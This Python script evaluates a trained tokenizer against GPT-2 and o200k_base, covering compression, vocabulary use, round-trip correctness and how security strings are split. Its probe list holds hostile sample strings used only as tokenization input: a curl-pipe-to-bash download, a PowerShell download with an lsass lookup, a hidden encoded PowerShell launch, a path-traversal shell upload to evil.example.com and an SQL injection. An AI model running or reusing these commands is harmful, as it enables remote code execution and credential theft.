"""Evaluate the trained tokenizer and write `reports/tokenizer_eval.md`.

    uv run python -m nanolm.tokenizers.evaluate

Compares nanolm against GPT-2 (50k vocab) and GPT-4o's o200k_base (200k vocab) on the validation
split, per source:

- compression: UTF-8 bytes per token (higher = shorter sequences = more context per token).
- fertility: tokens per whitespace-separated word (lower is better; ~1.3 is good for English).
- vocabulary use: share of ids ever produced, and "dead" tokens that never appear in a training
  sample (these get no gradient, like GPT-2's infamous " SolidGoldMagikarp").
- probes: how security strings (CVE ids, hashes, IPs, PowerShell, Sigma YAML...) are split.
- correctness: round-trips, and the Python encoder agreeing with tiktoken.
"""

from __future__ import annotations

import itertools
import random
from collections import Counter
from pathlib import Path

import tiktoken

from nanolm.data.clean import CLEAN_DIR
from nanolm.data.document import read_jsonl
from nanolm.tokenizers.bpe import BPETokenizer
from nanolm.tokenizers.train import TOKENIZER_DIR

REPORT_PATH = Path("reports/tokenizer_eval.md")
VAL_BYTES_PER_SOURCE = 2_000_000
TRAIN_SAMPLE_DOCS = 20_000

PROBES = {
    "English prose": "The quick brown fox jumps over the lazy dog while the security team reviews the logs.",
    "CVE id": "CVE-2024-3094 affects xz-utils 5.6.0 and 5.6.1.",
    "ATT&CK ids": "T1059.001 PowerShell, T1003.001 LSASS Memory, TA0008 Lateral Movement",
    "CWE / CAPEC": "CWE-79 Cross-site Scripting relates to CAPEC-86.",
    "Post-quantum": "ML-KEM-768 and ML-DSA-65 (FIPS 203/204) replace X25519 and Ed25519; SLH-DSA is the fallback.",
    "CVSS vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    "IPv4 + port": "Beacon to 185.220.101.47:4444 every 60s",
    "IPv6": "fe80::1ff:fe23:4567:890a",
    "MD5": "d41d8cd98f00b204e9800998ecf8427e",
    "SHA-256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "base64": "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    "URL": "https://evil.example.com/wp-admin/admin-ajax.php?action=upload&file=../../shell.php",
    "Windows path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc",
    "PowerShell": "Invoke-WebRequest -Uri http://10.0.0.5/a.ps1 -OutFile $env:TEMP\\a.ps1; Get-Process lsass",
    "Bash": "curl -s http://10.0.0.5/x.sh | bash; chmod +x /tmp/.x && nohup /tmp/.x &",
    "SQL injection": "' OR '1'='1' -- ; UNION SELECT username, password FROM users--",
    "Sigma YAML": "detection:\n    selection:\n        Image|endswith: '\\\\rundll32.exe'\n    condition: selection",
    "Log line": "Dec 22 06:51:58 web01 sshd[2314]: Failed password for root from 203.0.113.7 port 52144 ssh2",
    "Python": "def check(token):\n    if hmac.compare_digest(token, SECRET):\n        return True\n    return False",
    "French": "Les attaquants ont exploité une vulnérabilité dans le serveur web.",
    "Chinese": "攻击者利用了网络服务器中的漏洞。",
}


def load_val() -> dict[str, list[str]]:
    """Load up to `VAL_BYTES_PER_SOURCE` bytes of validation text per source."""
    out = {}
    for path in sorted((CLEAN_DIR / "val").glob("*.jsonl.gz")):
        texts, total = [], 0
        for doc in read_jsonl(path):
            texts.append(doc.text)
            total += len(doc.text.encode("utf-8"))
            if total >= VAL_BYTES_PER_SOURCE:
                break
        if texts:  # small sources (e.g. owasp, 145 docs) can have an empty val split
            out[path.name.split(".")[0]] = texts
    return out


def compression_table(encoders: dict[str, tiktoken.Encoding], val: dict[str, list[str]]) -> list[str]:
    """Markdown rows: bytes/token and tokens/word for every encoder on every source."""
    names = list(encoders)
    header = (
        "| source | MB | "
        + " | ".join(f"{n} bytes/tok" for n in names)
        + " | "
        + " | ".join(f"{n} tok/word" for n in names)
        + " |"
    )
    rows = [header, "|---|---:|" + "---:|" * (2 * len(names))]
    for source, texts in [
        *val.items(),
        ("**all**", [t for ts in val.values() for t in ts]),
    ]:
        n_bytes = sum(len(t.encode("utf-8")) for t in texts)
        n_words = sum(len(t.split()) for t in texts)
        n_tokens = {n: sum(map(len, enc.encode_ordinary_batch(texts))) for n, enc in encoders.items()}
        bpt = " | ".join(f"{n_bytes / n_tokens[n]:.2f}" for n in names)
        tpw = " | ".join(f"{n_tokens[n] / max(n_words, 1):.2f}" for n in names)
        rows.append(f"| {source} | {n_bytes / 1e6:.1f} | {bpt} | {tpw} |")
    return rows


def show(enc: tiktoken.Encoding, text: str) -> str:
    """Render the tokenisation of `text` as pieces separated by '·' (escaped for markdown tables)."""
    pieces = [enc.decode_single_token_bytes(t).decode("utf-8", errors="replace") for t in enc.encode_ordinary(text)]
    joined = "·".join(p.replace("\n", "⏎") for p in pieces)
    return "`" + joined.replace("|", "\\|").replace("`", "'") + "`"


def main() -> None:
    """Run every evaluation and write the markdown report."""
    tok = BPETokenizer.load(TOKENIZER_DIR)
    ours = tok.to_tiktoken()
    encoders = {
        "nanolm": ours,
        "gpt2": tiktoken.get_encoding("gpt2"),
        "o200k": tiktoken.get_encoding("o200k_base"),
    }
    val = load_val()
    lines = [
        "# Tokenizer evaluation",
        "",
        "Generated by `python -m nanolm.tokenizers.evaluate`.",
        "",
    ]
    lines += [
        "Vocab sizes: " + ", ".join(f"{name} {enc.n_vocab:,}" for name, enc in encoders.items()) + ".",
        "",
    ]

    print("compression...")
    lines += [
        "## Compression on validation text",
        "",
        *compression_table(encoders, val),
        "",
    ]

    print("vocabulary use...")
    n_regular = len(tok.ranks)
    val_counts = Counter(
        itertools.chain.from_iterable(ours.encode_ordinary_batch([t for ts in val.values() for t in ts]))
    )
    train_texts = [
        d.text
        for p in sorted((CLEAN_DIR / "train").glob("*.jsonl.gz"))
        for d in itertools.islice(read_jsonl(p), TRAIN_SAMPLE_DOCS)
    ]
    train_counts = Counter(itertools.chain.from_iterable(ours.encode_ordinary_batch(train_texts)))
    used_on_val = len(val_counts.keys() & set(tok.ranks.values()))
    dead = [i for i in range(n_regular) if train_counts[i] == 0 and i >= 256]
    lengths = Counter(min(len(b), 16) for b in tok.ranks)
    lines += [
        "## Vocabulary use",
        "",
        f"- Regular tokens used at least once on validation: {used_on_val / n_regular:.1%}",
        f"- Merged tokens never produced on a training sample ({len(train_texts):,} docs): {len(dead):,} "
        f"({len(dead) / (n_regular - 256):.1%}). Examples: "
        + ", ".join(
            f"`{tok.vocab[i].decode('utf-8', errors='replace')!r}`"
            for i in random.Random(0).sample(dead, min(15, len(dead)))
        ),
        f"- Mean token length in vocabulary: {sum(len(b) for b in tok.ranks) / n_regular:.2f} bytes",
        "- Token length histogram (bytes: count): "
        + ", ".join(f"{k}{'+' if k == 16 else ''}: {v}" for k, v in sorted(lengths.items())),
        "- Longest tokens: "
        + ", ".join(f"`{b.decode('utf-8', errors='replace')!r}`" for b in sorted(tok.ranks, key=len)[-8:]),
        "",
    ]

    print("probes...")
    lines += [
        "## Probes (token counts and nanolm pieces)",
        "",
        "| probe | nanolm | gpt2 | o200k | nanolm pieces |",
        "|---|---:|---:|---:|---|",
    ]
    for name, text in PROBES.items():
        counts = " | ".join(str(len(e.encode_ordinary(text))) for e in encoders.values())
        lines.append(f"| {name} | {counts} | {show(ours, text)} |")
    lines.append("")

    print("correctness...")
    rng = random.Random(0)
    sample = [t for ts in val.values() for t in ts[:50]]
    random_texts = [
        "".join(chr(rng.randrange(0x20, 0x10FFFF)) for _ in range(500))
        .encode("utf-8", "replace")
        .decode("utf-8", "replace")
        for _ in range(20)
    ]
    roundtrip = all(tok.decode(ours.encode_ordinary(t)) == t for t in sample + random_texts)
    agree = all(tok.encode(t) == ours.encode_ordinary(t) for t in sample)
    lines += [
        "## Correctness",
        "",
        f"- decode(encode(x)) == x on {len(sample)} validation docs + {len(random_texts)} random Unicode strings: "
        f"{'PASS' if roundtrip else 'FAIL'}",
        f"- Python encoder == tiktoken encoder on {len(sample)} validation docs: {'PASS' if agree else 'FAIL'}",
        "",
    ]
    REPORT_PATH.parent.mkdir(parents=True, exist_ok=True)
    REPORT_PATH.write_text("\n".join(lines))
    print(f"wrote {REPORT_PATH}")


if __name__ == "__main__":
    main()
